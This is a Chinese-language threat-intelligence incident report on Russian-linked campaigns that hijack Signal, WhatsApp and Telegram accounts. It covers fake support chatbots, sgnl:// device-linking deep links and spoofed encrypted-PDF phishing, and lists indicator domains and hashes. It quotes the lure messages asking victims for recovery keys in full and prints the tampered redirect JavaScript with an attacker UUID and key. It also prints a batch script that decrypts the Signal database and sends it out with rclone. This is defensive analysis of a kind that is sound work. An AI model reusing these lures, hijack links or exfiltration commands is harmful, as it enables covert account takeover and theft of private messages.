# [事件] Signal与WhatsApp假安全客服机器人与sgnl深链关联设备劫持（UNC5792与Star_Blizzard）

* **攻击类型**：密码框诱导 / 加密通讯软件账户接管与深链设备劫持（假安全客服机器人诱骗验证码/PIN/备份恢复密钥 + `sgnl://` / `tg://` / `wa.me` 关联设备二维码劫持 + 仿冒加密 PDF 凭据钓鱼）
* **活跃时间与地区**：2022 年至 2026 年 6 月（含 2023–2024 年 `COLDRIVER`/`COLDWASTREL` 战役、2024 年 11 月 `Star Blizzard` WhatsApp 活动、2025 年 2 月 GTIG 披露 `UNC5792`/`UNC4221`/`APT44`、2026 年 2 月 Unit 42 深链遥测、2026 年 3 月荷兰 AIVD/MIVD 通报、2026 年 6 月 FBI/CISA I-062626-PSA 通报） · 全球政要、外交官、军事人员、国防政策研究人员、乌军炮兵部队、流亡反对派、记者与民间NGO（波及美国、荷兰、乌克兰及多国目标） · 定量指标：微软与美国司法部自 2024-10-03 起查封关停 `Star Blizzard` 超 180 个钓鱼站点；Unit 42 离线爬虫日均检出约 75,000 个二维码（其中 15% 即日均超 11,000 次指向恶意链接），3% 为应用内深链（Telegram 占 44.7%、小红书/XHS Discover 占 1.8%、Line 占 0.8%），共捕获超 35,000 个含 Telegram 深链的二维码（其中 97% 为 `tg://login`，约五分之一的宿主页为恶意）
* **涉事软件与样本**：
  * **威胁行为体**：`UNC5792`（部分重合 CERT-UA `UAC-0195`）、`UNC4221`（CERT-UA `UAC-0185`）、`COLDRIVER`（又名 `Star Blizzard`、`SEABORGIUM`、`Callisto group`、`UNC4057`、`TA446`、`Blue Callisto`、`Blue Charlie`，归因于俄 FSB 第 18 中心 / TsIB 军事单位 64829，部分活动涉 FSB 边防局官员）、`COLDWASTREL`、`APT44`（`Sandworm` / `Seashell Blizzard`，俄 GRU）、`Turla`（FSB 第 16 中心）、`UNC1151`（白俄罗斯关联）
  * **受仿冒平台与工具**：`Signal`、`WhatsApp`、`Telegram`、`Line`、`Proton Drive`、`Proton Mail`、`Gmail`、乌军炮兵指挥系统 `Kropyva`、`HubSpot`（`dj-kqf04.eu1.hubspotlinksfree[.]com`）
  * **假客服账号与诱饵样本**：冒充 `Signal Support` 聊天机器人；仿冒加密 PDF 诱饵（如 `[forms]~encrypt.pdf`、`RS_version 1.3.pdf`，COLDRIVER 样本 SHA-256 含 `b07d54a178726ffb9f2d5a38e64116cbdc361a1a0248fb89300275986dc5b69d`、`0ded441749c5391234a59d712c9d8375955ebd3d4d5848837b8211c6b27a4e88`、`efa2fd8f8808164d6986aedd6c8b45bb83edd70ca4e80d7ff563a3fbc05eab89`、`384d3027d92c13da55ceef9a375e8887d908fd54013f49167946e1791730ba22`、`00664f72386b256d74176aacbe6d1d6f6dd515dd4b2fcb955f5e0f6f92fa078e`、`79f93e57ad6be28aae62d14135140289f09f86d3a093551bd234adc0021bb827`、`c1fa7cd73a14946fc760a54ebd0c853fab24a080cbf6b8460a949f28801e16fc`、`603221a64f2843674ad968970365f182c228b7219b32ab3777c265804ef67b0a`、`df9d77f3e608c92ef899e5acd1d65d87ce2fdb9aab63bbf58e63e6fd6c768ac3`；COLDWASTREL 样本 SHA-256：`4a9a2c2926b7b8e388984d38cb9e259fb4060cccc2d291c7910be030ae5301a3`）；篡改版群邀请 HTML 样本 `e078778b62796bab2d7ab2b04d6b01bf`（MD5）；`PINPOINT` 地理定位 JS 载荷；`Infamous Chisel`（Android）；`WAVESIGN` 批处理脚本（MD5：`a97a28276e4f88134561d938f60db495`、`b379d8f583112cad3cf60f95ab3a67fd`、`b27ff24870d93d651ee1d8e06276fa98`）
  * **关键钓鱼域名与 C2**：
    * `UNC5792` 仿冒 Signal 群邀请域名：`add-signal-group[.]com`、`add-signal-groups[.]com`、`group-signal[.]com`、`groups-signal[.]site`、`signal-device-off[.]online`、`signal-group-add[.]com`、`signal-group[.]site`、`signal-group[.]tech`、`signal-groups-add[.]com`、`signal-groups[.]site`、`signal-groups[.]tech`、`signal-security[.]online`、`signal-security[.]site`、`signalgroup[.]site`、`signals-group[.]com`
    * `UNC4221` 仿冒信号/Kropyva 域名：`signal-confirm[.]site`、`confirm-signal[.]site`、`signal-protect[.]host`、`teneta.join-group[.]online`、`teneta.add-group[.]site`、`group-teneta[.]online`、`helperanalytics[.]ru`、`teneta[.]group`、`group.kropyva[.]site`；Unit 42 后续观测：`snitch.open-group[.]site`、`gui.snitch-dev[.]site`、`gui.dev-snitch[.]site`、`kropyva-group[.]online`、`sgnl-web[.]org-status.nl`、`signal-qr[.]org`、`signal.skyriver[.]ch`
    * `Star Blizzard` WhatsApp 活动关联域：`civilstructgeo[.]org`、`aerofluidthermo[.]org`、`t[.]ly` 短链；Unit 42 捕获 WhatsApp 劫持域：`kzeva2010[.]sbs`、`xlq.wpybta[.]icu`、`wswwc[.]icu`、`awawc[.]icu`、`ve1edm[.]cc`、`ve2edm[.]cc`、`weppf[.]icu`；Telegram 劫持域：`fable.tele-tale[.]cn`、`Olb228hoki[.]live`、`radenspinrtp[.]cloud`
    * `COLDRIVER` / `COLDWASTREL` 邮件与 PDF 域：`ithostprotocol[.]com`、`xsltweemat[.]org`、`eilatocare[.]com`、`egenre[.]net`、`esestacey[.]net`、`ideaspire[.]net`、`togochecklist[.]com`、`vocabpaper[.]com`、`matalangit[.]org`；`protondrive[.]online`、`protondrive[.]services`、`protondrive[.]me`、`service-proton[.]me`
    * `APT44` 近距物理劫持服务器：`150.107.31[.]194:18000`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：多路径精准接触与信任建立（假客服私信 / 损坏二维码邮件 / 仿冒加密文档）

* **行为序列与强迫交互**：
  1. **路线 A —— 应用内假官方安全客服机器人私信（2026-03 AIVD & 2026-06 FBI/CISA）**：俄方威胁行为体在 Signal 与 WhatsApp 内创建伪装成官方安全团队的自动化支持账号（`Signal Support` 聊天机器人），直接向目标政要、外交官、军人、公务员及记者发送私信，谎称近期第三方设备盗号攻击频发，或宣称 Signal 正在更新服务条款与强制双因素验证，甚至捏造“同步故障导致消息与媒体永久丢失风险”，制造高度紧迫感。
  2. **路线 B —— 损坏二维码“破冰回信”与熟人冒充邮件（2024-11 `Star Blizzard` & 2024-08 `COLDRIVER`）**：
     * 在 **WhatsApp 劫持行动（2024 年 11 月）** 中，`Star Blizzard` 冒充美国政府官员发信，声称邀请收件人加入一个讨论“支持乌克兰 NGO 的最新非政府倡议”的 WhatsApp 群组，但在首封邮件中故意嵌入一张**无法扫描解析的损坏二维码**，迫使警惕性较高的目标主动回信索要替代方式，确认真人活跃后在第二封邮件中发送包裹在微软 Safe Links 内的 `t[.]ly` 短链。
     * 在 **“Rivers of Phish” 凭据钓鱼行动（2024 年）** 中，`COLDRIVER` 冒充受害者熟识的同事、资助机构或前外交官（如冒充前美驻乌大使联系 Steven Pifer，或冒充熟人联系 Proekt Media 出版人 Polina Machold），首封邮件常故意漏附所谓“待审阅草案 PDF”，待目标回复提醒后再发送看似经过 Proton Drive 端到端加密或微软无法预览的模糊 PDF 附件（如 `[forms]~encrypt.pdf`、`RS_version 1.3.pdf`）。
  3. **路线 C —— 战地近距物理接触与群邀请伪装（`UNC5792` / `UNC4221` / `APT44`）**：`UNC5792` 与 `UNC4221` 借可信联系人名义发送伪造的 Signal 群组邀请或乌军炮兵软件 `Kropyva` 联网模块页面；`APT44` 则直接向俄军前线部队提供工具，在战场缴获未锁定移动设备后由近距人员扫码绑定。
* **真实诱骗原话 / 界面文案**：

> **【FBI / CISA I-062626-PSA 图 1：假 Signal 官方安全客服机器人推送全文】**
> * `"Signal is here"`（“Signal 在此”）
> * `"Recently, attempts to hack users of our messenger with the connection of third-party devices to the account have become more frequent."`（“近期，通过向账户关联第三方设备来黑客入侵本通讯软件用户的企图变得更加频繁。”）
> * `"An investigation conducted jointly with the US government and European partners revealed that the attacks on accounts were carried out by hackers from Iran and post-Soviet countries."`（“与美国政府及欧洲伙伴联合开展的调查显示，针对账户的攻击是由来自伊朗和前苏联国家的黑客实施的。”）
> * `"In this regard, Signal updates Terms of Service & Privacy Policy, and introduces Mandatory Two-factor Verification for users."`（“鉴此，Signal 现更新《服务条款与隐私政策》，并为用户引入强制双因素验证。”）
> * `"Not to lose your messages and media, set up your Signal Backup (Settings -> Backups -> Enable backups -> View recovery key -> Copy to clipboard -> Next -> Enter the recovery key -> Next -> Continue -> Choose your backup plan)."`（“为避免丢失您的消息和媒体文件，请设置您的 Signal 备份（设置 -> 备份 -> 启用备份 -> 查看恢复密钥 -> 复制到剪贴板 -> 下一步 -> 输入恢复密钥 -> 下一步 -> 继续 -> 选择您的备份方案）。”）
> * `"Click the \"Accept\" button in the pop-up and stay tuned for security updates on our messenger."`（“点击弹窗中的‘接受’按钮，并持续关注我们通讯软件的安全更新。”）
> * `"Stay safe and thank you for using the most secure messenger with end-to-end encryption. If you have any questions, send /help"`（“请注意安全，感谢您使用最安全的端到端加密通讯软件。如有任何疑问，请发送 /help”）
>
> **【FBI / CISA I-062626-PSA 图 2：数据同步故障恢复话术全文】**
> * `"Action Required: Data Recovery Needed"`（“需要操作：需进行数据恢复”）
> * `"Your Signal Account data (messages and media) is at risk of permanent loss due to a sync issue."`（“由于同步问题，您的 Signal 账户数据（消息和媒体）存在永久丢失的风险。”）
> * `"To avoid losing your messages and media: 1. Go to Settings -> Backups -> Configure -> Enable Backups -> View Recovery Key. 2. Copy the recovery key to your clipboard. 3. Paste the key into this chat."`（“为避免丢失您的消息和媒体：1. 前往 设置 -> 备份 -> 配置 -> 启用备份 -> 查看恢复密钥。2. 将恢复密钥复制到剪贴板。3. 将密钥粘贴到此聊天中。”）
> * `"This links your existing backup to your account. Failure to do this may result in losing access to your account and all stored data."`（“此操作将把您现有的备份关联至您的账户。若未完成此操作，可能导致您失去账户访问权限及所有已存储数据。”）
>
> **【Citizen Lab 报告图 1：仿冒 Proton Drive 加密 PDF 诱饵界面文案】**
> * `"[forms]~encrypt.pdf"`
> * `"These files were shared using end-to-end encryption. To ensure their security we store them in Proton Drive, the cloud storage service you can trust"`（“这些文件采用端到端加密共享。为确保安全，我们将其存储在您可信赖的云存储服务 Proton Drive 中”）
> * `"Open in Proton Drive"`（“在 Proton Drive 中打开”）
> * `"Hmm… looks like this file doesn’t have a preview we can show you"`（COLDRIVER 仿微软无法预览报错文案：“嗯……此文件似乎没有可向您显示的预览”）
>
> **【原文转述话术（Microsoft 报告）】**
> * `Star Blizzard` 冒充美国政府官员在邮件中宣称附带用于加入讨论“支持乌克兰 NGO 的最新非政府倡议（the latest non-governmental initiatives aimed at supporting Ukraine NGOs）”的 WhatsApp 群组二维码。

![阶段 1 实景（报告原图）：Citizen Lab 披露的 COLDRIVER 仿冒 Proton Drive 加密文档 PDF 诱饵页面（背景虚化正文配合引导点击按钮）](../../assets/report_screenshots/p2_cred/citizenlab-ca-ad2e387751_5dd66ea0.png)

#### 阶段 2：协议深链偷梁换柱、恶意二维码与浏览器指纹筛选

* **行为序列与强迫交互**：
  1. **`sgnl://` 群邀请深链调包（`UNC5792`）**：攻击者完整克隆正版 `signal.group` 群组邀请网页，将网页中原本负责跳转到群聊的 `doRedirect()` 脚本逻辑由 `"sgnl://signal.group/" + window.location.hash` 篡改为恶意设备绑定深链 `'sgnl://linkdevice?uuid=<攻击者UUID>&pub_key=<攻击者公钥>'`。
  2. **仿军用套件与二级诱导页（`UNC4221` & Unit 42）**：`UNC4221` 搭建高仿乌军 `Kropyva` 联网模块的网页（如 `teneta.add-group[.]site`），或假冒 Signal 安全告警页（`signal-protect[.]host`）、官方配对指引页（`signal-confirm[.]site`），页面直接嵌入或跳转到包含攻击者密钥的“关联新设备”二维码，同时悄悄加载 `PINPOINT` 脚本调用浏览器 GeoLocation API 采集受害者地理位置。Unit 42 亦观测到同类深链二维码被用于 Telegram（`tg://login?token=...`）与 WhatsApp（`https://wa[.]me/settings/linked_devices#2@...`）。
  3. **WhatsApp 群邀请网页转跳与加密文档指纹筛选（`Star Blizzard` & `COLDRIVER`）**：点击 `Star Blizzard` 发送的 `t[.]ly` 链接后，页面显示看似正规的 `"To join the US-Ukraine NGOs Group..."` 网页，但其中展示的二维码实为 WhatsApp Web 的“关联设备”登录二维码；而在 `COLDRIVER` 的邮件分支中，受害者点击 PDF 按钮后，第一阶段域名先运行经 Hunter PHP Javascript Obfuscator 混淆的指纹采集脚本并视情况弹出 `hCaptcha` 人机验证，通过后方跳转至第二阶段预填受害者邮箱的 Gmail 或 Proton Mail 钓鱼登录页。
* **真实诱骗原话 / 界面文案**：

> **【GTIG 报告图 5 / Unit 42 报告图 13：仿冒 Kropyva 与 Signal 二维码诱导页按钮原话】**
> * `"Авторизуватись у Signal"`（乌克兰语：“登录 Signal”）
> * `"Login using Signal"`（“使用 Signal 登录”）
>
> **【Microsoft 报告图 3：WhatsApp 关联设备二维码钓鱼页引导标题】**
> * `"To join the US-Ukraine NGOs Group, follow..."`（“如需加入 US-Ukraine NGOs 群组，请按以下步骤操作……”）

#### 阶段 3：端内强迫交互、原生弹窗授权与验证码/恢复密钥索取

* **行为序列与强迫交互**：
  1. **原生客户端无密码关联确认（`sgnl://` / `tg://` / `wa.me`）**：受害者在手机端点击伪装成“加入群组”的按钮或用手机 Signal / WhatsApp / Telegram 扫描网页二维码后，操作系统的 URI 路由直接拉起原生通讯软件客户端的「关联新设备（Link New Device）」授权确认界面，诱使受害者误以为是在“验证入群”或“登录网页”，从而直接确认将攻击者控制的桌面端/网页端绑定至自身账户。
  2. **假客服聊天框索要验证码、PIN 与云端备份恢复密钥（2026-03 至 2026-06）**：在假客服机器人路线中，受害者被引导在聊天窗内直接发送短信验证码与账户 PIN 码；2026 年 6 月最新变种则进一步以“防数据丢失”为由，一步步指挥受害者进入端内菜单 `Settings -> Backups -> Configure -> Enable Backups -> View Recovery Key`，复制生成的 Signal 备份恢复密钥并直接粘贴回假客服聊天窗口。
  3. **传统邮箱凭据与 2FA 拦截（`COLDRIVER`）**：在 `COLDRIVER` 网页分支中，受害者在预填了自身邮箱地址的高仿登录框输入密码及动态 2FA 验证码，由后端钓鱼代理（如 Evilginx）实时截获。
* **真实诱骗原话 / 界面文案**：

> **【FBI / CISA I-062626-PSA：引导端内路径操作原话】**
> * `"1. Go to Settings -> Backups -> Configure -> Enable Backups -> View Recovery Key. 2. Copy the recovery key to your clipboard. 3. Paste the key into this chat."`（“1. 前往 设置 -> 备份 -> 配置 -> 启用备份 -> 查看恢复密钥。2. 将恢复密钥复制到剪贴板。3. 将密钥粘贴到此聊天中。”）

#### 阶段 4：静默消息镜像、群聊改名潜伏与持久历史备份收割

* **行为序列与强迫交互**：
  1. **跨设备实时消息窃听**：一旦关联设备成功或凭据/验证码被提交，攻击者控制的 Signal Desktop、WhatsApp Web（配合浏览器消息导出插件）或 Telegram 会话即可在不触发任何漏洞利用的前提下，与受害者手机同步接收所有后续一对一加密对话、群聊消息及媒体附件；同时通过 `PINPOINT` 获取受害者实时地理坐标。
  2. **伪装“已注销账号”长期潜伏群聊（2026-03 AIVD）**：攻击者接管账号后，有时会在群聊中将受控账号的显示名称修改为 `'Deleted account'`（已注销账号）等不易察觉的名称以混迹群成员列表；或利用窃得的群链接加入敏感群组。
  3. **云端历史消息解密与跨账号跨周期持久化（2026-06 FBI/CISA）**：当攻击者骗取到 Signal **Backup Recovery Key（备份恢复密钥）** 后，不仅可立即下载并解密账户全部历史消息与媒体，且即使受害者察觉异常后注销原账号并用同一手机号重新注册新账号，只要未在设置中手动重新生成新的恢复密钥，该旧密钥对新账号依然有效，攻击者仍可借此接管新账号。
  4. **终端侧数据库直接窃取（补充协作支线）**：针对已被入侵的 Windows/Android 终端，`APT44`（`WAVESIGN` + `Infamous Chisel`）、`Turla` 与 `UNC1151` 还会直接窃取并解密本地 Signal 数据库文件（`db.sqlite` 与 `config.json`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（注：AIVD 披露攻击者常将受控账号在群组中的显示名篡改为 `'Deleted account'` 以掩护潜伏）。

---

### 真实样本静态逆向与代码对抗特征

1. **`UNC5792` 恶意篡改 Signal 群邀请页 `doRedirect()` 对比代码（GTIG Figure 2 & Figure 3）**：
   正版页面校验 `window.location.hash` 并跳转群协议：
   ```javascript
   function doRedirect() {
   if (window.location.hash) {
   var redirect = "sgnl://signal.group/" + window.location.hash
   document.getElementById('go-to-group').href = redirect
   window.location = redirect
   } else {
   document.getElementById('join-button').innerHTML = "No group found."
   window.onload = doRedirect
   ```
   `UNC5792` 篡改版本（如 MD5 `e078778b62796bab2d7ab2b04d6b01bf`）删除群组判断逻辑，硬编码攻击者实例 `uuid` 与 `pub_key` 触发设备绑定：
   ```javascript
   function doRedirect() {
   var redirect = 'sgnl://linkdevice
   uuid=h_8WKmzwam_jtUeoD_NQyg%3D%3D
   pub_key=Ba0212mHrGIy4t%2FzCCkKkRKwiS0osyeLF4j1v8DKn%2Fg%2B'
   //redirect=encodeURIComponent(redirect)
   document.getElementById('go-to-group').href = redirect
   window.location = redirect
   window.onload = doRedirect
   ```
2. **多通讯软件深链滥用 URI 格式（Unit 42 实样遥测）**：
   * Telegram 登录接管深链：`tg://login?token=AQJgx85oZgPcBRoIg76p-8BBy4nB4Wpel-PvZ8Og7t_--A`
   * WhatsApp 关联设备深链：`https://wa[.]me/settings/linked_devices#2@vxFKwMU92ToQ60n6gPIw/SLkNcoYVu1XKW+/zMiBEuslO63jfBCCZX/f1mOrkxrAqkp4DaSzq5MX7CcvOJqrNDSJQRLKgXP7K2A=,tZrifOdd4aLBy9nrncQVsa0WqVcYmJnFSs8nEpt3URs=,DfpvHVSe6SmZWxAgVdYXsYz2FsD7DQ3NgmGybCNMHHY=,Ipp5goLgYXXn+7Swuw+pGX77EFECRemAHS5gfOJE7G4=,1`
3. **`COLDRIVER` 与 `COLDWASTREL` 恶意 PDF 对象与元数据特征（Citizen Lab）**：
   * `COLDRIVER` PDF 采用 `%PDF-1.4`、`LibreOffice 7.0` 生成、语言 `en-US`、每份文档随机分配英文作者名（如 `Talon Blackburn`、`Carley Rivers`），内嵌唯一第一阶段域名（且域名注册后静置至少 30 天方投入使用，Hostinger 托管每约 24 小时轮换 IP）或 HubSpot 跳转链；浏览器指纹脚本使用 `Hunter PHP Javascript Obfuscator` 混淆。
   * `COLDWASTREL` PDF 采用 `%PDF-1.5`、语言 `ru-RU`、作者统一为 `"User"`，多目标复用同一仿冒域名（如 `protondrive[.]online`）直接托管钓鱼套件。

![静态特征实景（报告原图）：Citizen Lab 对比 River of Phish 样本与 COLDRIVER 归因 PDF 内部对象流（含 %PDF-1.4、LibreOffice、/Author 与 /URI 外链节点）](../../assets/report_screenshots/p2_cred/citizenlab-ca-ad2e387751_f976cbd3.png)

4. **终端侧 Signal 本地数据库窃密脚本（GTIG Figure 7–9）**：
   * **`APT44` `WAVESIGN`（Windows Batch）**：调用 `sqlcipher.exe` 注入密钥解密 `db.sqlite`、用 `sqldiff.exe` 计算增量差异，并通过 Rclone（`rc.exe`）外传至 `si:SignalFresh/sqlorig`：
   ```bat
   C:\ProgramData\Signal\Storage\sqlcipher.exe %old% "PRAGMA key=""x'%key%'"";select count(*) from sqlite_master;ATTACH DATABASE '%old_dec%' AS plaintext KEY '';SELECT sqlcipher_export('plaintext');DETACH DATABASE plaintext;"
   C:\ProgramData\Signal\Storage\sqldiff.exe --primarykey --vtab %old_dec% %new_dec% > %diff_name%
   C:\ProgramData\Signal\Storage\rc.exe copy -P -I --log-file=C:\ProgramData\Signal\Storage\rclog.txt --log-level INFO C:\ProgramData\Signal\Storage\Signal\sqlorig si:SignalFresh/sqlorig
   ```
   * **`Turla`（PowerShell）** 与 **`UNC1151`（Robocopy）**：分别打包/镜像 `%AppData%\Roaming\SIGNAL\config.json` 与 `sql\db.sqlite` 至共享目录或 `C:\Users\Public\data\signa` 待外泄。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Citizen Lab: Rivers of Phish — Sophisticated Phishing Targeting Encrypted Messengers (2024-08-14)](https://citizenlab.ca/research/sophisticated-phishing-targets-russias-perceived-enemies-around-the-globe)
  * [Microsoft Security Blog: New Star Blizzard Spear-Phishing Campaign Targets WhatsApp Accounts via QR Linking (2025-01-16)](https://www.microsoft.com/en-us/security/blog/2025/01/16/new-star-blizzard-spear-phishing-campaign-targets-whatsapp-accounts)
  * [Google Threat Intelligence Group: Signals of Trouble — UNC5792 & UNC4221 Targeting Signal Messenger via sgnl:// Deep Links (2025-02-19)](https://cloud.google.com/blog/topics/threat-intelligence/russia-targeting-signal-messenger)
  * [Palo Alto Networks Unit 42: Phishing on the Edge of Web & Mobile Using App-Auth Deep-Link QR Codes (2026-02-13)](https://unit42.paloaltonetworks.com/qr-codes-as-attack-vector)
  * [AIVD Netherlands: Cyber Campaign Targeting Signal & WhatsApp via Fake Support ChatBots (2026-03-09)](https://english.aivd.nl/latest/news/2026/03/09/russia-targets-signal-and-whatsapp-accounts-in-cyber-campaign)
  * [FBI / CISA Public Service Announcement I-062626-PSA: Targeting Signal Backup Recovery Keys & PINs (2026-06-26)](https://www.ic3.gov/PSA/2026/PSA260626)
